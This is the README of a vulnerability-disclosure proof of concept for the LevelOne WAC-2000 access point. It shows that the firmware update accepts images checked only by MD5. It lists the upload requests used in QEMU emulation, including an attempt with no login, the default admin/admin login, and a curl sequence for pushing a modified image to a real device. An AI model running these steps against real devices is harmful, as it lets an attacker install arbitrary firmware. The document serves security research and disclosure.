# PoC — LevelOne WAC-2000 (B11-25): MD5-only firmware update

Everything here was run on the Tsinghua server (QEMU 10.2.1) against the unmodified
`WAC-2000-V1-Build20230426144318-EN.zip` (SHA-256 `678b8f32…ef1dba4`).

## Files

| File | Purpose |
|---|---|
| `make_poc_image.py` | Builds attacker-modified images (Python stdlib only): `poc_accepted.bin` (header MD5 recomputed over the modified payload) and `poc_badmd5.bin` (same modification, official MD5 left in the header). The modification is a marker in the uImage "Image Name" field; the uImage header CRC is recomputed so the image stays well-formed. |
| `emu/unpack.py` | ZIP -> `*.ubin` -> LZMA kernel -> embedded LZMA newc CPIO (stdlib only) |
| `emu/run_emulation.sh` | One-shot driver: unpack, build images, Level-2 run, Level-1 boot + HTTP PoC |
| `emu/pack.py`, `emu/pre`, `emu/board-setup` | Boot recipe: vendor CPIO + appended lab archive, two PCnet NICs, synthetic MAC partition, vendor `/init` unchanged |
| `emu/pocwatch` | Guest-side observer (reads only; installs three RAM stand-ins after the vendor boot) |
| `emu/run_poc.py` | Host driver: boots QEMU, sends the HTTP requests, saves every raw response |
| `emu/summarize.py` | Prints the step table from `out/level1/result.json` |
| `emu/out/` | Real captured output of the run reported in README.md (`level1/summary.txt`, `level1/console_poc.txt`, `level1/*.http`, `level2_sysupgrade.txt`, `qemu.cmd`) |

## Run

```sh
bash poc/emu/run_emulation.sh \
    /home/tangzhizhuo/FirmwareUpdateAudit/downloads/batch_11/levelone/WAC-2000-V1-Build20230426144318-EN.zip \
    /tmp/b11-25-out            # outputs (a scratch dir /tmp/b11-25-out/_work is created and left behind)
```

About 4 minutes: boot ~30 s, four uploads ~9 s each, then a 150 s observation window.
One QEMU VM, 256 MB, loop-back port forward only (`restrict=on`).

## What the driver sends (all plain HTTP to 127.0.0.1:<port> -> guest 192.168.188.1:80)

| Step | Request | Cookie | Expected |
|---|---|---|---|
| A | `POST /cgi-bin/dev_manage?opcode=4&UPGRADE_RESET=0&UPGRADE_HOUR=0&UPGRADE_MIN=0`, multipart field `filename` = `poc_accepted.bin` | none, no prior login | accepted in the emulated (device-MAC error) state: staged, `sysupgrade` run, flash written, reboot scheduled |
| login | `POST /cgi-bin/login`, `opcode=1&username=admin&password=admin` | — | `{"result": "1", ...}` (token withheld when `check_mac` is 0; it is stored in `/var/usertoken`) |
| B | same upload | `stork=0000000000000000` | accepted in the emulated state |
| C | same upload | `stork=<session token>` | accepted: flash written |
| D | same upload with `poc_badmd5.bin` | valid token | `sysupgrade` runs but rejects: no write, no reboot |

## Lab stand-ins (guest RAM only, installed after the vendor boot; vendor files on flash are untouched)

1. The Malta machine has no MTD: `/dev/mtdblock3` (the partition `sysupgrade` writes) is a
   regular file, truncated after each write so every step can be observed.
2. `/sbin/delayreboot.sh` (called 3 s after a successful write) logs the call instead of
   rebooting, so the evidence can be collected from the same boot.
3. `/bin/sysupgrade` is a logging wrapper; the vendor binary is kept byte-identical as
   `/bin/sysupgrade.real` (md5 `932692daafde9ccd8b3d0a104548b8a9`, verified in the guest) and
   produces all verdict lines shown. The CGI normally discards its output.
4. `/dev/mtdblock2` (factory MAC partition) is a synthetic 64 KiB file with two unicast MACs;
   it does not pass the vendor MAC authentication (`Mac Address ERROR`, `check_mac: 0`).
5. The physical reset-button monitor (`checkreset`) is disabled; it rebooted the VM at ~31 s.

## curl equivalent on a real device (not executed here)

```sh
python3 poc/make_poc_image.py WAC-2000-V1-Build20230426144318-EN.ubin poc_accepted.bin
curl -s -X POST http://<device>/cgi-bin/login -d 'opcode=1&username=admin&password=admin'
curl -s -b 'stork=<token>' -F 'filename=@poc_accepted.bin' \
     'http://<device>/cgi-bin/dev_manage?opcode=4&UPGRADE_RESET=0&UPGRADE_HOUR=0&UPGRADE_MIN=0'
# {"result":"0","lanip":""}  -> /bin/sysupgrade /var/upgrade_sw.bin, reboot ~4 s later
```
